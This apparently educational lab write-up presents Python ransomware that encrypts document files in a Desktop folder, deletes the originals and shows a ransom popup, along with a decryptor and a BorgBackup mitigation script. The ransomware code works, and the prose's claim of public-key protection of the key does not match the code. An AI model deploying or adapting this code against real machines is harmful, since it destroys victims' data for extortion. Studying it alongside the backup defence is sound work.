# RANSOMWARE FINAL 
## This is for Educational Purposes only and should not be used against anyone outside of test environments

As the attacker, our goal was to develop a basic Python script capable of encrypting files within a specific directory on our own devices, using a predefined encryption key. To maintain control and avoid unintended damage, we implemented several safeguards:

Specific Target Directory: We limited the encryption to a particular directory on the Desktop instead of targeting the entire file system. This precision helps contain the encryption process to a controlled environment, reducing the risk of widespread data loss.
Selective File Encryption: Our script is designed to specifically target files with certain extensions, such as .txt, .pdf, and .docx. This allows us to focus on commonly used document formats that might be of particular interest or value.
File Blacklisting: To prevent potential operational disruptions, we excluded certain file types from encryption, including .sys, .ini, and .exe. These file types are crucial for system stability and software functionality; encrypting them could render the device unusable, which is not our objective given the controlled nature of this experiment.
The ransomware process itself involves several steps:

Generating a Random Symmetric Key: Stored in memory (smem), this key is used for the encryption of files.
Encrypting Target Files: Each file within the specified directory and matching the criteria is encrypted using smem and renamed with a new extension to indicate encryption.
Deleting Original Files: After encryption, original files are removed to ensure the encrypted versions replace them.
Securing the Symmetric Key: The key in memory is then cleared to secure the encryption process, and an encrypted version (smem-enc) is stored on disk, protected by a public key.

## Encryption

```
import os, sys, time
from cryptography.fernet import Fernet
from tkinter import messagebox
import tkinter as tk

# Key Generation and save it to a file
key = Fernet.generate_key()
with open('Ransom.key', 'wb') as filekey:
    filekey.write(key)

# Function to Encrypt Files
def encrypt_file(file_path, key):
    fernet = Fernet(key)
    with open(file_path, 'rb') as file:
        file_data = file.read()
        encrypted_data = fernet.encrypt(file_data)
    with open(file_path + '.encrypted', 'wb') as encrypted_file:
        encrypted_file.write(encrypted_data)

# Ransom Message
def show_popup(message):
    root = tk.Tk()
    root.withdraw() 
    messagebox.showinfo("RANSOMWARE ALERT", message)
    root.mainloop()

# Folder location of where to encrypt the files.
directory_path = "/home/maxwell/Desktop/Happy Files"

# The Blacklisted portion helps to make sure I don't Encrypt anything that actually matters on the system. While the Allowed portion helps me see what files I am allowed to encrypt.
Do_Not_Touch = ['.dll', '.exe', '.sys', '.ini']
Destroy = ['.txt', '.pdf', '.docx']

for root, dirs, files in os.walk(directory_path):
    for file in files:
        file_path = os.path.join(root, file)
        file_ext = os.path.splitext(file_path)[1].lower()

        if file_ext in Destroy and file_ext:
            encrypt_file(file_path, key)
            time.sleep(1)
            os.remove(file_path)

# Ransomware Popup
message_text = "RANSOMWARE ALERT! Your files have been encrypted. Contact us for instructions on how to decrypt them."
show_popup(message_text)
sys.exit()
```
## Decryption
```
import os
from cryptography.fernet import Fernet

# Load the encryption key from the saved file
def load_key():
    with open('Ransom.key', 'rb') as filekey:
        key = filekey.read()
    return key

# Function to decrypt files
def decrypt_file(encrypted_file_path, key):
    fernet = Fernet(key)
    with open(encrypted_file_path, 'rb') as encrypted_file:
        encrypted_data = encrypted_file.read()
        print("Encrypted Data:", encrypted_data)  # Debugging statement
        decrypted_data = fernet.decrypt(encrypted_data)
    return decrypted_data

# Folder location where the encrypted files are stored
encrypted_directory_path = "/home/maxwell/Desktop/Happy Files"

# Load the encryption key
key = load_key()
print("Encryption Key:", key)  # Debugging statement

# Decrypt files with the .encrypted extension
for root, dirs, files in os.walk(encrypted_directory_path):
    for file in files:
        if file.endswith('.encrypted'):
            encrypted_file_path = os.path.join(root, file)
            print("Decrypting:", encrypted_file_path)  # Debugging statement
            decrypted_data = decrypt_file(encrypted_file_path, key)
            decrypted_file_path = encrypted_file_path.replace('.encrypted', '')
            with open(decrypted_file_path, 'wb') as decrypted_file:
                decrypted_file.write(decrypted_data)
            os.remove(encrypted_file_path)
            print(f"File '{decrypted_file_path}' Decrypted.")

print("All files decrypted successfully.")

```
## Mitigation with BorgBackup
BorgBackup is a backup tool that can help protect your files from ransomware, which is a type of malware that encrypts your files and then deletes the originals. Here's a simpler explanation of how it works:

Continuous and Secure Backups: BorgBackup keeps saving your files continuously. It encrypts these backups, which means that even if ransomware hits your computer, it can't mess with these saved backups.

Saves Space and Time: Borg only saves the changes made since the last backup, not the whole file every time. This makes backups quicker and uses less space.

Protects Backup from Changes: Once Borg makes a backup, it can be set so that nothing can change or delete it. This is really helpful if you're dealing with ransomware because it means your backups are safe.

To fight against ransomware, you can schedule BorgBackup to run at certain times every day. If ransomware attacks your computer, you can use Borg to go back to your files as they were before the attack and get rid of any files the ransomware changed. This way, you can quickly recover your files and reduce any disruption caused by the ransomware.

```
#!/bin/bash

# Configuration
REPO="/home/maxwell/Desktop/Backups"
SOURCE="/home/maxwell/Desktop"
export BORG_PASSPHRASE='Buddy'

# Initialize the repository if not already done
if ! borg list $REPO &> /dev/null; then
    echo "Initializing Borg repository..."
    borg init --encryption=repokey-blake2 $REPO
else
    echo "Repository already initialized."
fi

# Create a backup
echo "Starting backup..."
borg create --verbose --filter AME --list --stats --compression lz4 --exclude-caches \
            $REPO::'{hostname}-{now:%Y-%m-%d_%H:%M:%S}' $SOURCE

# Pruning settings - keeping last 7 daily, 4 weekly, and 6 monthly archives
echo "Pruning repository..."
borg prune --list --prefix '{hostname}-' --show-rc --keep-daily=7 --keep-weekly=4 --keep-monthly=6 $REPO

# Check for errors
exit_status=$?
if [ $exit_status -eq 0 ]; then
    echo "Backup and Prune finished successfully"
elif [ $exit_status -eq 1 ]; then
    echo "Backup and/or Prune finished with warnings"
else
    echo "Backup and/or Prune finished with errors"
fi
```